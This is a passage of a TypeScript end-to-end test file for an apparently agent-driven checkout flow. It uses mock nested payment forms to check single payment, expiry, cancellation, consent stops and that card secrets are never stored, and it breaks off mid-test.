  const NESTED_PROCESSOR_FORM = `<!doctype html><body>
      <form id="card" onsubmit="return false">
        <label>Card Number * <input id="cc" name="cardNumber" autocomplete="cc-number" /></label>
        <label>Exp. Date * <input id="exp" name="expirationDate" placeholder="MM/YY" autocomplete="cc-exp" /></label>
        <label>Card Code <input id="cvc" name="cardCode" autocomplete="cc-csc" /></label>
        <label>First Name <input id="first" name="firstName" /></label>
        <label>Last Name <input id="last" name="lastName" /></label>
        <label>Zip <input id="zip" name="zip" autocomplete="postal-code" /></label>
        <button id="pay" type="button" disabled>Pay</button>
      </form>
      <script>
        const ids = ['cc', 'exp', 'cvc', 'first', 'last', 'zip'];
        const value = (id) => document.getElementById(id).value.trim();
        const check = () => { document.getElementById('pay').disabled = !ids.every((id) => value(id)); };
        for (const id of ids) document.getElementById(id).addEventListener('input', check);
        window.__payClicks = 0;
        const onPay = () => {
          window.__payClicks += 1;
          window.__paid = { first: value('first'), last: value('last'), zip: value('zip') };
          window.parent.postMessage({ paid: true }, 'https://events.example');
        };
        document.getElementById('pay').addEventListener('click', onPay);
      </script>
    </body>`;
  /** The same form from a processor that swaps in a new, enabled Pay button once it accepts the card. */
  const RERENDERING_PROCESSOR_FORM = NESTED_PROCESSOR_FORM.replace(
    "const check = () => { document.getElementById('pay').disabled = !ids.every((id) => value(id)); };",
    `const check = () => {
          const pay = document.getElementById('pay');
          if (!pay.disabled || !ids.every((id) => value(id))) return;
          const fresh = pay.cloneNode(true);
          fresh.disabled = false;
          fresh.addEventListener('click', onPay);
          pay.replaceWith(fresh);
        };`,
  );

  /** The same form from a processor that checks the card for a moment before it enables Pay. */
  const SLOW_PROCESSOR_FORM = NESTED_PROCESSOR_FORM.replace(
    "const check = () => { document.getElementById('pay').disabled = !ids.every((id) => value(id)); };",
    `const check = () => {
          if (!ids.every((id) => value(id))) return;
          setTimeout(() => { document.getElementById('pay').disabled = false; }, 800);
        };`,
  );
  /** The same form from a processor that shows its own policy, unticked, once it accepts the card. */
  const PROCESSOR_POLICY = 'I acknowledge the non-refundable cancellation policy';
  const POLICY_PROCESSOR_FORM = NESTED_PROCESSOR_FORM.replace(
    "const check = () => { document.getElementById('pay').disabled = !ids.every((id) => value(id)); };",
    `const check = () => {
          if (!ids.every((id) => value(id)) || document.getElementById('policy')) return;
          setTimeout(() => {
            document.getElementById('pay').insertAdjacentHTML(
              'beforebegin',
              '<label><input id="policy" type="checkbox" /> ${PROCESSOR_POLICY}</label>',
            );
            document.getElementById('pay').disabled = false;
          }, 800);
        };`,
  );
  /** The same form from a processor that keeps Pay disabled until the test enables it. */
  const HELD_PROCESSOR_FORM = NESTED_PROCESSOR_FORM.replace(
    "const check = () => { document.getElementById('pay').disabled = !ids.every((id) => value(id)); };",
    'const check = () => {};',
  );
  /** Page script that shows the processor's policy, unticked, just before its Pay button. */
  const SHOW_PROCESSOR_POLICY = `document.getElementById('pay').insertAdjacentHTML(
    'beforebegin',
    '<label><input id="policy" type="checkbox" /> ${PROCESSOR_POLICY}</label>',
  );`;

  function serveNestedProcessorCheckout(result: 'receipt' | 'delayed' | 'details' = 'receipt'): void {
    fixture.serve('https://accept.authorize.net/e2e/hosted', NESTED_PROCESSOR_FORM);
    fixture.serve(
      'https://events.example/e2e/checkout-modal',
      `<!doctype html><body>
      <div role="dialog" aria-label="Checkout">
        <h2>Order summary</h2>
        <p>1 x General Admission $25.00</p>
        <p>Fees $2.72</p>
        <p>Total $27.72</p>
        <div>
          <label>Email <input id="email" type="email" value="aya@example.test" /></label>
          <label><input id="updates" type="checkbox" checked /> Keep me updated on more events and news from this organizer</label>
        </div>
        <iframe src="https://accept.authorize.net/e2e/hosted" title="Payment" style="width:600px;height:420px"></iframe>
        <div id="done"></div>
      </div>
      <script>
        window.addEventListener('message', (event) => {
          if (event.origin !== 'https://accept.authorize.net' || !event.data?.paid) return;
          const done = document.getElementById('done');
          done.textContent = 'Processing payment';
          setTimeout(() => {
            done.innerHTML = '${result}' === 'details'
              ? '<p>Payment successful</p><p>Transaction ID: PAY-123</p><label>Attendee name <input required></label><button>Complete order</button>'
              : '<h2>Thanks for your order</h2><p>Order #EVT-2772</p>';
          }, '${result}' === 'receipt' ? 0 : '${result}' === 'delayed' ? 11_500 : 3500);
        });
      </script>
    </body>`,
    );
    fixture.serve(
      'https://events.example/e2e/checkout',
      `<!doctype html><body>
      <h1>Spring Gala</h1>
      <iframe src="https://events.example/e2e/checkout-modal" title="Checkout" style="width:800px;height:760px"></iframe>
    </body>`,
    );
  }

  function frameAt(fragment: string): import('playwright-core').Frame {
    const frame = page.frames().find((candidate) => candidate.url().includes(fragment));
    if (!frame) throw new Error(`Missing frame ${fragment}`);
    return frame;
  }

  async function approveNestedCheckout(
    requestId: string,
    scenario: 'card-approved' | 'card-approved-without-postal-code' = 'card-approved',
  ): Promise<string> {
    await gotoGuarded('https://events.example/e2e/checkout', `${requestId}-nav`);
    const payRef = refIn(await observePage(page, async () => undefined), 'Pay');
    writeControl({ linkScenario: scenario });
    const started = await purchase(requestId, payRef, {
      total: '27.72',
      currency: 'USD',
      items: ['1 x General Admission'],
    });
    expect(started).toMatchObject({ status: 'awaiting_external_approval', site: 'events.example' });
    let authorityId: string | undefined;
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), async (_queue, id) => {
      authorityId = id;
    });
    if (!authorityId) throw new Error('expected the approved payment to queue its commit');
    return authorityId;
  }

  it.each(['without recovery', 'after recovery'] as const)(
    'waits for the same Link card through verification, then fills and presses exactly once %s',
    verifyDelayedCard,
    45_000,
  );

  async function verifyDelayedCard(mode: 'without recovery' | 'after recovery'): Promise<void> {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const authority = await approveNestedCheckout('slow-card');
    const queue = makeFakeQueue();
    const intents = new PaymentIntentStore(getDb());
    const initial = await intents.activeForJob(job.id);
    const queued = vi.mocked(queue.enqueueInternal);
    await enqueuePurchaseCommit(queue, authority);
    const first = queued.mock.calls[0][3];
    writeControl({ linkScenario: 'card-approved-without-card' });
    const before = Date.now();
    const waiting = await executeAuthorizedPurchase(await makeContext(first), authority);
    expect(waiting).toMatchObject({ status: 'requires_action', repeat_safe: false });
    const held = await intents.activeForJob(job.id);
    expect(held).toMatchObject({
      state: 'requires_action',
      authority_id: authority,
      external_request_id: initial?.external_request_id,
    });
    const deadline = Date.parse(held!.expires_at!);
    expect((await new PurchaseAuthorityStore(getDb()).get(authority))?.expires_at).toBe(held?.expires_at);
    expect(deadline).toBeGreaterThanOrEqual(before + 300_000);
    expect(deadline).toBeLessThanOrEqual(Date.now() + 300_000);
    expect(await queue.store.hasCheckoutPageHold(job.id)).toBe(true);
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    expect(await getDb().get('SELECT COUNT(*) AS n FROM gws_ea_browser_purchase_attempts')).toEqual({ n: 0 });
    expect(readCliRecords().some((r) => r.args[1] === 'cancel')).toBe(false);

    // Restoring the queue must not immediately issue a card or try a new authorization.
    if (mode === 'after recovery') {
      await recoverBrowserPurchases(queue);
      await recoverBrowserPaymentIntents(queue);
      await resumeBrowserPurchaseCommits(queue);
    }
    expect(queued).toHaveBeenCalledTimes(1);
    expect(await executeAuthorizedPurchase(await makeContext('duplicate-request'), authority)).toMatchObject({
      status: 'requires_action',
      repeat_safe: false,
    });
    expect((await intents.activeForJob(job.id))?.expires_at).toBe(held?.expires_at);

    writeControl({ linkScenario: 'three-d-secure' });
    await pollExternalPaymentIntentsOnce(queue, enqueuePurchaseCommit);
    expect(sentCards.some((c) => c.content.includes('finish_setup'))).toBe(true);
    expect(JSON.stringify(waiting)).not.toContain('finish_setup');
    expect((await intents.activeForJob(job.id))?.expires_at).toBe(held?.expires_at);
    expect(queued).toHaveBeenCalledTimes(1);

    const link = getBrowserPaymentProvider('link')!;
    const poll = vi.spyOn(link, 'pollAuthorization').mockResolvedValue({ ok: true, status: 'approved' });
    writeControl({ linkScenario: 'card-approved' });
    vi.useFakeTimers({ toFake: ['Date'], shouldAdvanceTime: true });
    try {
      vi.setSystemTime(before + 240_000);
      await pollExternalPaymentIntentsOnce(queue, enqueuePurchaseCommit);
      await pollExternalPaymentIntentsOnce(queue, enqueuePurchaseCommit);
      expect(poll).toHaveBeenCalledWith(initial?.external_request_id);
      expect(queued).toHaveBeenCalledTimes(2);
      const resumed = queued.mock.calls[1][3];
      expect(resumed).not.toBe(first);
      expect(await executeAuthorizedPurchase(await makeContext(resumed), authority)).toMatchObject({
        status: 'placed',
      });
      expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(1);
      expect(await getDb().get('SELECT COUNT(*) AS n FROM gws_ea_browser_purchase_attempts')).toEqual({ n: 1 });
      expect(readCliRecords().filter((r) => r.args[1] === 'create')).toHaveLength(1);
      expect(readCliRecords().filter((r) => r.args[1] === 'request-approval')).toHaveLength(1);
      expect(readCliRecords().some((r) => r.args[1] === 'cancel')).toBe(false);
      await assertNoSecretInDb([LINK_TEST_CARD.number, LINK_TEST_CARD.cvc]);
    } finally {
      vi.useRealTimers();
    }
  }

  it('expires an approved payment at five minutes without polling again or placing the order', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const authority = await approveNestedCheckout('expire-no-card');
    const link = getBrowserPaymentProvider('link')!;
    const poll = vi.spyOn(link, 'pollAuthorization');
    vi.spyOn(link, 'issueCredential').mockResolvedValueOnce({
      ok: false,
      step: 'issue',
      cause: 'card_not_issued',
      retryable: true,
    });
    const queue = makeFakeQueue();
    const intents = new PaymentIntentStore(getDb());
    vi.useFakeTimers({ toFake: ['Date'] });
    try {
      const start = Date.now();
      await executeAuthorizedPurchase(await makeContext('waiting-at-cutoff'), authority);
      const held = await intents.activeForJob(job.id);
      expect(held?.expires_at).toBe(new Date(start + 300_000).toISOString());
      vi.setSystemTime(start + 300_000);
      await pollExternalPaymentIntentsOnce(queue, enqueuePurchaseCommit);
      expect(poll).not.toHaveBeenCalled();
      expect(queue.enqueueInternal).not.toHaveBeenCalled();
      expect(await intents.get(held!.id)).toMatchObject({ state: 'aborted', abort_reason: 'expired' });
      expect(readCliRecords().filter((r) => r.args[1] === 'cancel')).toHaveLength(1);
      expect(await queue.store.hasCheckoutPageHold(job.id)).toBe(false);
      expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    } finally {
      vi.useRealTimers();
    }
  }, 45_000);

  it('caps the verification wait at the existing purchase authority deadline', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const authority = await approveNestedCheckout('short-authority');
    const cutoff = new Date(Date.now() + 90_000).toISOString();
    await getDb().run('UPDATE gws_ea_browser_authorities SET expires_at = ? WHERE id = ?', cutoff, authority);
    writeControl({ linkScenario: 'card-approved-without-card' });
    const result = await executeAuthorizedPurchase(await makeContext('short-authority-issue'), authority);
    expect(result).toMatchObject({ status: 'requires_action' });
    const waiting = await new PaymentIntentStore(getDb()).activeForJob(job.id);
    expect(waiting?.expires_at).toBe(cutoff);
    expect((await new PurchaseAuthorityStore(getDb()).get(authority))?.expires_at).toBe(cutoff);
    expect(
      await getDb().get(
        'SELECT expires_at FROM pending_approvals WHERE approval_id = ?',
        waiting!.status_card_approval_id,
      ),
    ).toEqual({ expires_at: cutoff });
  }, 30_000);

  it('expires a restart response received after the initial credential request crossed its deadline', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const authority = await approveNestedCheckout('late-restart');
    const intents = new PaymentIntentStore(getDb());
    const link = getBrowserPaymentProvider('link')!;
    vi.spyOn(link, 'issueCredential').mockImplementationOnce(async () => {
      const current = await intents.activeForJob(job.id);
      await intents.shortenExpiry(current!, new Date().toISOString());
      return { ok: false, cause: 'requires_action', nextAction: fundingAction };
    });
    const result = await executeAuthorizedPurchase(await makeContext('late-restart-issue'), authority);
    expect(result).toEqual({ status: 'expired', repeat_safe: false });
    expect(sentCards.some((card) => card.content.includes(fundingAction.actionUrl))).toBe(false);
    expect(readCliRecords().filter((r) => r.args[1] === 'cancel')).toHaveLength(1);
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
  }, 30_000);

  const fundingAction = {
    type: 'funding_missing',
    displayMessage: 'Add a funding card in Link',
    actionUrl: 'https://app.link.com/add-funding-card',
    resolution: 'create_new_spend_request_after_completion',
    expiresAt: null,
  } as const;

  it.each(['immediate', 'polled'] as const)(
    'delivers restart instructions privately after %s approval',
    verifyRestart,
    45_000,
  );
  async function verifyRestart(approval: 'immediate' | 'polled'): Promise<void> {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    if (approval === 'polled') await approveNestedCheckout('restart-at-issue');
    else {
      await gotoGuarded('https://events.example/e2e/checkout', 'immediate-nav');
      writeControl({ linkScenario: 'card-approved-at-create' });
    }
    const link = getBrowserPaymentProvider('link')!;
    vi.spyOn(link, 'issueCredential').mockResolvedValueOnce({
      ok: false,
      cause: 'requires_action',
      nextAction: fundingAction,
    });
    const ref = refIn(await observePage(page, async () => undefined), 'Pay');
    const outcome = await purchase('issue-needs-restart', ref, {
      total: '27.72',
      currency: 'USD',
      items: ['1 x General Admission'],
    });
    // The tool renders only message when present, hiding the status and next step.
    expect(outcome).toEqual({
      status: 'requires_action_restart',
      provider: 'Link',
      site: 'events.example',
      resolution: 'create_new_spend_request_after_completion',
      repeat_safe: true,
    });
    expect(readCliRecords().filter((r) => r.args[1] === 'cancel')).toHaveLength(1);
    const instructions = sentCards.filter((c) => c.content.includes('https://app.link.com/add-funding-card'));
    expect(instructions).toHaveLength(1);
    expect(instructions[0].platformId).toBe('spaces/dm-principal');
    expect(instructions[0].content).toContain('Add a funding card in Link');
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
  }

  it.each(['issuance', 'card retirement'] as const)(
    'honors a recorded cancellation during %s even if the finalizer has to retry',
    async (phase) => {
      await enableConnectedLink();
      serveNestedProcessorCheckout();
      const authority = await approveNestedCheckout('cancel-before-commit');
      const intents = new PaymentIntentStore(getDb());
      const intent = await intents.activeForJob(job.id);
      const cancel = async (): Promise<void> => {
        // The rejection is durable, but the finalizer fails before it can set cancel_requested.
        vi.spyOn(PaymentIntentStore.prototype, 'requestIntentCancel').mockRejectedValueOnce(new Error('interrupted'));
        expect(
          await handleApprovalsResponse({
            questionId: intent!.status_card_approval_id!,
            value: 'reject',
            userId: 'users/principal',
            channelType: 'gchat',
            platformId: 'spaces/dm-principal',
            threadId: null,
          }),
        ).toBe('accepted');
        expect(await intents.get(intent!.id)).toMatchObject({ state: 'issuing', cancel_requested: 0 });
      };
      if (phase === 'issuance') {
        const link = getBrowserPaymentProvider('link')!;
        const issue = link.issueCredential.bind(link);
        vi.spyOn(link, 'issueCredential').mockImplementationOnce(async (...args) => {
          const issued = await issue(...args);
          await cancel();
          return issued;
        });
      } else {
        const detach = approvalLifecycle.detachApproval;
        vi.spyOn(approvalLifecycle, 'detachApproval').mockImplementationOnce(async (id) => {
          await cancel();
          return detach(id);
        });
      }
      const result = await executeAuthorizedPurchase(await makeContext('delayed-cancellation'), authority);
      expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
      expect(result).toMatchObject({ status: 'withdrawn', reason: 'cancelled' });
      expect(await getDb().get('SELECT COUNT(*) AS n FROM gws_ea_browser_purchase_attempts')).toEqual({ n: 0 });
      await resumeRejectedApprovals();
      expect(readCliRecords().filter((r) => r.args[1] === 'cancel')).toHaveLength(1);
      expect(await intents.activeForJob(job.id)).toBeUndefined();
    },
    45_000,
  );

  it('keeps Cancel working during verification and rejects an approval arriving after cancellation', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const authority = await approveNestedCheckout('cancel-during-verification');
    const link = getBrowserPaymentProvider('link')!;
    vi.spyOn(link, 'issueCredential').mockResolvedValueOnce({
      ok: false,
      cause: 'requires_action',
      nextAction: {
        type: 'three_d_secure',
        displayMessage: 'Verify with your bank',
        actionUrl: 'https://app.link.com/verify-on-issue',
        resolution: 'auto_resume',
        expiresAt: null,
      },
    });
    const pending = await executeAuthorizedPurchase(await makeContext('request-card'), authority);
    expect(pending).toMatchObject({ status: 'requires_action', repeat_safe: false });
    expect(JSON.stringify(pending)).not.toContain('verify-on-issue');
    expect(sentCards.filter((card) => card.content.includes('verify-on-issue'))).toHaveLength(1);
    const queue = makeFakeQueue();
    const intents = new PaymentIntentStore(getDb());
    const held = await intents.activeForJob(job.id);
    vi.spyOn(link, 'pollAuthorization').mockImplementationOnce(async () => {
      await handleApprovalsResponse({
        questionId: held!.status_card_approval_id!,
        value: 'reject',
        userId: 'users/principal',
        channelType: 'gchat',
        platformId: 'spaces/dm-principal',
        threadId: null,
      });
      return { ok: true, status: 'approved' };
    });
    await pollExternalPaymentIntentsOnce(queue, enqueuePurchaseCommit);
    expect(queue.enqueueInternal).not.toHaveBeenCalled();
    expect(readCliRecords().filter((r) => r.args[1] === 'cancel')).toHaveLength(1);
    expect(await intents.activeForJob(job.id)).toBeUndefined();
    expect(await new PurchaseAuthorityStore(getDb()).liveForJob(job.id)).toBeUndefined();
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    expect(await queue.store.hasCheckoutPageHold(job.id)).toBe(false);
  }, 45_000);

  it('keeps looking for a receipt when the merchant frame detaches during the final button check', async () => {
    serveNestedProcessorCheckout();
    await gotoGuarded('https://events.example/e2e/checkout', 'detach-modal');
    const merchant = frameAt('checkout-modal');
    await merchant.locator('#done').evaluate((node) => (node.textContent = 'Payment successful'));
    const button = merchant.getByRole('button', { name: 'Complete order' }).first();
    const visible = button.isVisible.bind(button);
    vi.spyOn(merchant, 'getByRole').mockReturnValueOnce(button);
    vi.spyOn(button, 'first').mockReturnValueOnce(button);
    vi.spyOn(button, 'isVisible').mockImplementationOnce(async () => {
      await (await merchant.frameElement()).evaluate((node) => node.remove());
      return visible();
    });
    const facts = { site: 'events.example', origin: 'https://accept.authorize.net' };
    expect(await merchantPaymentProgress(page, facts)).toEqual({ kind: 'unreadable' });
    expect(merchant.isDetached()).toBe(true);
    await page.locator('body').evaluate((node) => (node.innerHTML = '<p>Order confirmed</p><p>Order #ARRIVED-123</p>'));
    const progress = await waitForPaymentResult(
      await makeContext('after-detach'),
      page,
      facts,
      { kind: 'quiet' },
      async (confirmations) => confirmations.find((item) => item.reference === 'ARRIVED-123')?.reference,
    );
    expect(progress).toEqual({ kind: 'placed', placed: 'ARRIVED-123' });
  });

  it('ignores old and unrelated payment messages and stops checking on interruption', async () => {
    serveNestedProcessorCheckout();
    await gotoGuarded('https://events.example/e2e/checkout', 'evidence-nav');
    const processor = frameAt('authorize.net');
    const merchant = frameAt('checkout-modal');
    const facts = { site: 'events.example', origin: 'https://accept.authorize.net' };
    const quiet = await merchantPaymentProgress(page, facts);
    expect(quiet.kind).toBe('quiet');
    await processor
      .locator('body')
      .evaluate((node) => node.insertAdjacentHTML('beforeend', '<p>Payment successful</p>'));
    expect(await merchantPaymentProgress(page, facts)).toEqual({ kind: 'processor' });
    await merchant
      .locator('#done')
      .evaluate((node) => (node.innerHTML = '<p>Payment successful</p><button>Complete order</button>'));
    const baseline = await merchantPaymentProgress(page, facts);
    expect(baseline.kind).toBe('details');
    const context = await makeContext('no-time-for-receipt');
    const limited = { ...context, remaining: () => 1500 };
    const noReceipt = vi.fn(async () => undefined);
    expect(await waitForPaymentResult(limited, page, facts, baseline, noReceipt)).toEqual({ kind: 'unconfirmed' });
    const abort = new AbortController();
    abort.abort();
    noReceipt.mockClear();
    expect(
      await waitForPaymentResult({ ...context, signal: abort.signal }, page, facts, { kind: 'quiet' }, noReceipt),
    ).toEqual({ kind: 'unconfirmed' });
    expect(noReceipt).not.toHaveBeenCalled();
    await merchant.locator('#done').evaluate((node) => (node.textContent = 'Payment declined'));
    expect(await waitForPaymentResult(limited, page, facts, { kind: 'quiet' }, noReceipt)).toEqual({
      kind: 'unconfirmed',
    });
    await processor.getByText('Payment successful', { exact: true }).evaluate((node) => node.remove());
    expect(await waitForPaymentResult(limited, page, facts, quiet, noReceipt)).toMatchObject({
      kind: 'declined',
    });
    const stale = await merchantPaymentProgress(page, facts);
    expect(await waitForPaymentResult(limited, page, facts, stale, noReceipt)).toEqual({ kind: 'unconfirmed' });
    expect(await waitForPaymentResult(limited, page, facts, baseline, noReceipt)).toEqual({ kind: 'unconfirmed' });
  }, 30_000);

  it.each(['Payment successful', 'Still working'])(
    'retains the observed status if the tab closes after “%s”',
    async (text) => {
      serveNestedProcessorCheckout();
      await gotoGuarded('https://events.example/e2e/checkout', 'payment-tab-close');
      await frameAt('checkout-modal')
        .locator('#done')
        .evaluate((node, value) => (node.textContent = value), text);
      const context = await makeContext('tab-close');
      const result = await waitForPaymentResult(
        context,
        page,
        { site: 'events.example', origin: 'https://accept.authorize.net' },
        { kind: 'quiet' },
        async () => {
          await page.close();
          return undefined;
        },
      );
      expect(result.kind).toBe(text === 'Payment successful' ? 'merchant_reported_paid' : 'unconfirmed');
    },
  );

  it('retains merchant success when cancellation interrupts the receipt polling delay', async () => {
    serveNestedProcessorCheckout();
    await gotoGuarded('https://events.example/e2e/checkout', 'cancel-after-paid');
    await frameAt('checkout-modal')
      .locator('#done')
      .evaluate((node) => (node.textContent = 'Payment successful'));
    const context = await makeContext('cancel-after-paid');
    const controller = new AbortController();
    const result = await waitForPaymentResult(
      { ...context, signal: controller.signal },
      page,
      { site: 'events.example', origin: 'https://accept.authorize.net' },
      { kind: 'quiet' },
      async () => {
        setTimeout(() => controller.abort(), 15);
        return undefined;
      },
    );
    expect(controller.signal.aborted).toBe(true);
    expect(result).toEqual({ kind: 'merchant_reported_paid' });
  }, 30000);

  it('remembers a brief merchant payment success when the next page has no receipt', async () => {
    serveNestedProcessorCheckout();
    await gotoGuarded('https://events.example/e2e/checkout', 'brief-payment');
    const result = frameAt('checkout-modal').locator('#done');
    await result.evaluate((node) => (node.textContent = 'Payment successful'));
    const context = await makeContext('brief-success');
    let probes = 0;
    const answer = await waitForPaymentResult(
      { ...context, remaining: () => (probes >= 2 ? 1500 : 60000) },
      page,
      { site: 'events.example', origin: 'https://accept.authorize.net' },
      { kind: 'quiet' },
      async () => {
        probes++;
        await result.evaluate((node) => (node.textContent = 'Thank you'));
        return undefined;
      },
    );
    expect(probes).toBe(2);
    expect(answer).toEqual({ kind: 'merchant_reported_paid' });
  }, 30000);

  it('waits through processing for a delayed receipt without a second payment', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout('delayed');
    const id = await approveNestedCheckout('late-receipt');
    const answer = await executeAuthorizedPurchase(await makeContext('late-receipt-commit'), id);
    expect(answer).toMatchObject({ status: 'placed', order_number: 'EVT-2772', repeat_safe: false });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(1);
    expect(await new PurchaseAuthorityStore(getDb()).unconfirmedOf(job.id)).toEqual([]);
    expect(sentCards.at(-1)?.content).not.toContain('https://app.link.com/');
  }, 45_000);

  it('keeps the latest confirmation when a receipt arrives while the payment update is in flight', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout('details');
    const id = await approveNestedCheckout('racing-receipt');
    let release!: () => void;
    const held = new Promise<void>((resolve) => {
      release = resolve;
    });
    const deliver = vi.fn(
      async (_channel: string, platformId: string, _thread: string | null, _sender: string, content: string) => {
        if (content.includes('reports that your payment went through')) await held;
        sentCards.push({ platformId, content });
        return 'edited';
      },
    );
    setDeliveryAdapter({ deliver });
    const attempt = executeAuthorizedPurchase(await makeContext('receipt-in-flight'), id);
    const store = new PurchaseAuthorityStore(getDb());
    try {
      await vi.waitFor(
        () =>
          expect(deliver.mock.calls.some((call) => call[4].includes('reports that your payment went through'))).toBe(
            true,
          ),
        { timeout: 20000 },
      );
      const [unconfirmed] = await store.unconfirmedOf(job.id);
      const recorded = recordPurchaseOutcome(
        { thread: job.thread_id, attempt_id: unconfirmed.id, outcome: 'placed', source: 'email' },
        (await resolveSession('main', 'dm-principal', null, 'agent-shared')).session,
        makeFakeQueue,
      );
      await vi.waitFor(async () => expect((await store.attempt(unconfirmed.id))?.resolution).toBe('committed'));
      release();
      await Promise.all([attempt, recorded]);
      expect(sentCards.at(-1)?.content).toContain('Order confirmed.');
    } finally {
      release();
      await attempt;
    }
  }, 45000);

  it('distinguishes payment success from a ticket that still needs details and blocks a second payment', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout('details');
    const id = await approveNestedCheckout('needs-details');
    const answer = await executeAuthorizedPurchase(await makeContext('details-commit'), id);
    expect(answer).toMatchObject({
      status: 'unconfirmed',
      payment_status: 'merchant_reported_paid',
      repeat_safe: false,
    });
    const store = new PurchaseAuthorityStore(getDb());
    const [attempt] = await store.unconfirmedOf(job.id);
    expect(attempt.resolution).toBeNull();
    expect(
      await getDb().get('SELECT site FROM gws_ea_browser_purchase_blocks WHERE site = ?', attempt.site),
    ).toBeTruthy();
    expect(sentCards.at(-1)?.content).toContain('reports that your payment went through');
    expect(sentCards.at(-1)?.content).not.toContain('retry');
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(1);
    expect(await frameAt('checkout-modal').getByRole('button', { name: 'Complete order' }).isVisible()).toBe(true);
    const recorded = await recordPurchaseOutcome(
      { thread: job.thread_id, attempt_id: attempt.id, outcome: 'placed', source: 'email' },
      (await resolveSession('main', 'dm-principal', null, 'agent-shared')).session,
      makeFakeQueue,
    );
    expect(recorded).toMatchObject({ status: 'recorded', outcome: 'placed' });
    expect(sentCards.at(-1)?.content).toContain('Order confirmed');
    expect(sentCards.at(-1)?.content).not.toContain('https://app.link.com/');
  }, 45_000);

  it('pays a processor card form nested in the merchant checkout frame, with split names and a Pay that enables once filled', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-nested');
    // The consent pass reached the merchant's frame around the processor's: its marketing opt-in is off.
    expect(await frameAt('checkout-modal').evaluate('document.getElementById("updates").checked')).toBe(false);

    const committed = await executeAuthorizedPurchase(await makeContext('req-nested-commit'), authorityId);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'EVT-2772' });
    expect(await frameAt('authorize.net').evaluate('window.__paid')).toEqual({
      first: 'Alex',
      last: 'Morgan',
      zip: '94110',
    });
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  it('places nothing and cancels the Link approval when the filled card form never enables Pay', async () => {
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    const { number: pan, cvc } = LINK_TEST_CARD;

    // No billing postal code: the processor keeps Pay disabled.
    const authorityId = await approveNestedCheckout('req-disabled', 'card-approved-without-postal-code');
    const outcome = await executeAuthorizedPurchase(await makeContext('req-disabled-commit'), authorityId);
    expect(outcome).toMatchObject({ status: 'not_placed', reason: 'fill_failed' });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    expect(readCliRecords().some((r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel')).toBe(true);
    const attempt = await getDb().get<{ resolution: string | null }>(
      'SELECT resolution FROM gws_ea_browser_purchase_attempts',
    );
    expect(attempt?.resolution).toBe('not_committed');
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  it('presses the Pay button a processor re-renders once it accepts the card', async () => {
    expect(RERENDERING_PROCESSOR_FORM).not.toBe(NESTED_PROCESSOR_FORM);
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    fixture.serve('https://accept.authorize.net/e2e/hosted', RERENDERING_PROCESSOR_FORM);
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-rerender');
    const committed = await executeAuthorizedPurchase(await makeContext('req-rerender-commit'), authorityId);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'EVT-2772' });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(1);
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  it('waits for a Pay button the processor enables only after filling ends, and presses it once', async () => {
    expect(SLOW_PROCESSOR_FORM).not.toBe(NESTED_PROCESSOR_FORM);
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    fixture.serve('https://accept.authorize.net/e2e/hosted', SLOW_PROCESSOR_FORM);
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-slow');
    const committed = await executeAuthorizedPurchase(await makeContext('req-slow-commit'), authorityId);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'EVT-2772' });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(1);
    await assertNoSecretInDb([pan, cvc]);
  }, 45_000);

  it('stops for the principal, pressing nothing, when an agreement appears as Pay enables', async () => {
    expect(POLICY_PROCESSOR_FORM).not.toBe(NESTED_PROCESSOR_FORM);
    await enableConnectedLink();
    serveNestedProcessorCheckout();
    fixture.serve('https://accept.authorize.net/e2e/hosted', POLICY_PROCESSOR_FORM);
    const { number: pan, cvc } = LINK_TEST_CARD;

    const authorityId = await approveNestedCheckout('req-late-policy');
    const outcome = await executeAuthorizedPurchase(await makeContext('req-late-policy-commit'), authorityId);
    expect(outcome).toMatchObject({ status: 'stopped', reason: 'consent_required', repeat_safe: true });
    expect(await frameAt('authorize.net').evaluate('window.__payClicks')).toBe(0);
    expect(readCliRecords().some((r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel')).toBe(true);
    const stops = await getDb().all<{ id: string; wording: string }>(
      'SELECT id, wording FROM gws_ea_browser_consent_stops',
    );
    expect(stops.map((stop) => stop.wording)).toEqual([PROCESSOR_POLICY]);
    // The job's later notice carries the same stop, so the agent can ask for the agreement from either.
    const authority = await getDb().get<{ outcome_json: string }>(
      'SELECT outcome_json FROM gws_ea_browser_authorities WHERE id = ?',
      authorityId,
    );
